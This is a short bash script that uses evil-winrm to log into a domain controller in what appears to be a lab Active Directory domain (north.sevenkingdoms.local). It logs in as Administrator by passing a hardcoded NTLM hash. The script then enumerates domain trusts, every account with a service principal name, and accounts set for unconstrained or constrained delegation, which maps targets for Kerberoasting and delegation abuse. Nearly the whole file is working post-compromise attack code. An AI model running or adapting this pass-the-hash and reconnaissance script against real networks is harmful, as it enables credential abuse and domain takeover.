#!/usr/bin/env bash
# Comprehensive attack-surface map from a privileged vantage:
# all trusts, every SPN, every delegation in north.sevenkingdoms.local.

evil-winrm -i winterfell.north.sevenkingdoms.local \
  -u Administrator -H dbd13e1c4e338284ac4e9874f7de6ef4 <<'PS_EOF'
Import-Module ActiveDirectory
Write-Host "[*] === Trust relationships (Get-ADTrust) ==="
Get-ADTrust -Filter * | Select Name, Source, Target, Direction, TrustType | Format-Table -AutoSize
Write-Host ""
Write-Host "[*] === Trust relationships (nltest /domain_trusts /v) ==="
nltest /domain_trusts /v
Write-Host ""
Write-Host "[*] === All accounts with an SPN (servicePrincipalName attribute set) ==="
Get-ADObject -Filter {servicePrincipalName -like "*"} -Properties servicePrincipalName |
  Select Name, @{N='SPNs';E={($_.servicePrincipalName) -join ' ; '}} | Format-Table -Wrap -AutoSize
Write-Host ""
Write-Host "[*] === Unconstrained delegation accounts (TRUSTED_FOR_DELEGATION) ==="
Get-ADObject -LDAPFilter "(userAccountControl:1.2.840.113556.1.4.803:=524288)" -Properties userAccountControl |
  Select Name, ObjectClass | Format-Table -AutoSize
Write-Host ""
Write-Host "[*] === Constrained delegation accounts (msDS-AllowedToDelegateTo set) ==="
Get-ADObject -LDAPFilter "(msDS-AllowedToDelegateTo=*)" -Properties msDS-AllowedToDelegateTo, userAccountControl |
  Select Name, @{N='AllowedToDelegateTo';E={($_.'msDS-AllowedToDelegateTo') -join ' ; '}}, @{N='ProtocolTransition';E={($_.userAccountControl -band 16777216) -ne 0}} |
  Format-Table -Wrap -AutoSize
exit
PS_EOF
